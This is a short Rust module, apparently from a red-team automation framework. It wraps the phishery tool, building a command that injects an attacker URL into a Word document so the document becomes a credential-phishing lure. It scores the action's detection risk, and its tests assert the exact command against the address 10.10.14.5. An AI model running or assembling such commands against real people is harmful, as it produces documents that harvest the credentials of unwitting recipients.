use crate::backends::{Ability, AbilityParams, RiskScore};

pub struct Phishery;

impl Ability for Phishery {
    fn id(&self) -> &'static str { "phishery_inject" }
    fn name(&self) -> &'static str { "Phishery" }
    fn category(&self) -> &'static str { "phishing" }

    fn build_command(&self, params: &AbilityParams) -> Result<String, String> {
        let input = params.get("input_docx").ok_or("missing required param: input_docx")?;
        let output = params.get("output_docx").ok_or("missing required param: output_docx")?;
        let url = params.get("url").ok_or("missing required param: url")?;
        Ok(format!("phishery -i {input} -o {output} -u {url} -r -b"))
    }

    fn editable_fields(&self) -> &'static [&'static str] {
        &["input_docx", "output_docx", "url"]
    }

    fn risk(&self) -> RiskScore {
        RiskScore { detection_risk: 0.5, reversibility: 1.0, blast_radius: 1.0 }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builds_exact_command() {
        let p = AbilityParams::new()
            .with("input_docx", "template.docx")
            .with("output_docx", "out.docx")
            .with("url", "http://10.10.14.5/");
        assert_eq!(Phishery.build_command(&p).unwrap(), "phishery -i template.docx -o out.docx -u http://10.10.14.5/ -r -b");
    }

    #[test]
    fn requires_url() {
        let p = AbilityParams::new().with("input_docx", "template.docx").with("output_docx", "out.docx");
        assert_eq!(Phishery.build_command(&p).unwrap_err(), "missing required param: url");
    }
}
